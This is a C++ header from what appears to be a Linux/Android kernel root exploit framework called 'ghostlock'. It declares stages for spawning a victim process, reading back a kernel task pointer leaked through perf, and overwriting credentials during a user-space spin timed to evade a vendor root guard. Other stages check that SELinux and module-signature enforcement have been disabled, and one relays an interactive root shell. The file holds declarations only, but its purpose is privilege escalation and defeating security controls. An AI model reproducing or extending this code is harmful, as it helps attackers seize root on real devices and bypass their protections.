#ifndef GHOSTLOCK_VICTIM_PROCESS_HPP
#define GHOSTLOCK_VICTIM_PROCESS_HPP

#include "common.h"
#include "session/victim_context.hpp"

#include <optional>

namespace ghostlock::session::victim {
    /* Verification contexts handed to retry_write_stage callbacks. */
    struct w2_stage_context {
        VictimContext &pipes;
        /* Victim spin window (session/victim_spin.h): the victim busy-waits in
         * user space across the credential write so a vendor root guard that
         * compares credentials at syscall entry/exit never sees the change. */
        int32_t spin_armed = 0;
        int32_t victim_dead = 0;
        uint32_t spin_seq = 0;
    };

    /* Pre-write hook for the W2 credential stage: puts the victim into its
     * user-space spin and waits for it to report armed. Returns 1 when armed,
     * 0 when the spin could not be established (the blocked-read protocol then
     * applies). Body-free when the victim is gone. */
    int32_t arm_w2_spin(void *context);

    /* Release a spin the stage is giving up on. Idempotent. */
    void release_victim_spin(w2_stage_context &stage);

    struct w3_stage_context {
        VictimContext &pipes;
        int32_t leaf_to_target8; /* 1: leaf write lands on [target+8], 0: [target] */
    };

    /* Fork the victim and read back the task pointer perf leaked. Returns
     * nullopt when the fork/pipe setup failed (retryable). */
    struct VictimSpawn {
        pid_t pid;
        uintptr_t task;
    };

    std::optional<VictimSpawn> spawn_victim(VictimContext &p);

    /* Copy GHOSTLOCK_SHELL_IN_FD / OUT_FD above the route's fd range so the
     * select snapshot/dup2 cannot rebind or close them mid-run. Call first
     * in main(); no-op unless both shell IO env vars are unset. */
    void pin_root_shell_io_fds(void);

    /* Relay the root-shell debug arm's pty master to the caller's terminal
     * until the interactive shell exits. EOF on the input side only stops
     * input forwarding; it never closes the master. Returns 0 on normal exit. */
    int32_t run_root_shell_relay(VictimContext &p);

    /* Module-signature enforcement knob (`CONFIG_MODULE_SIG_FORCE` or the
     * `module.sig_enforce` cmdline). Returns 1 when `/sys/module/module/parameters/
     * sig_enforce` reads Y/1, 0 when N/0 or the file is absent (CONFIG_MODULE_SIG=n),
     * -1 on any other read error. */
    int32_t read_sig_enforce_state(void);

    /* Stage verification callbacks. */
    int32_t verify_selinux_stage(void *context);

    /* Success (1) when the sig_enforce knob now reads 0/N; 0 still enforced;
     * -1 when the knob cannot be read. */
    int32_t verify_sig_enforce_stage(void *context);

    int32_t verify_w2_stage(void *context);

    int32_t verify_seccomp_probe_stage(void *context);

    int32_t verify_leaf_dir_stage(void *context);
} // namespace ghostlock::session::victim

#endif
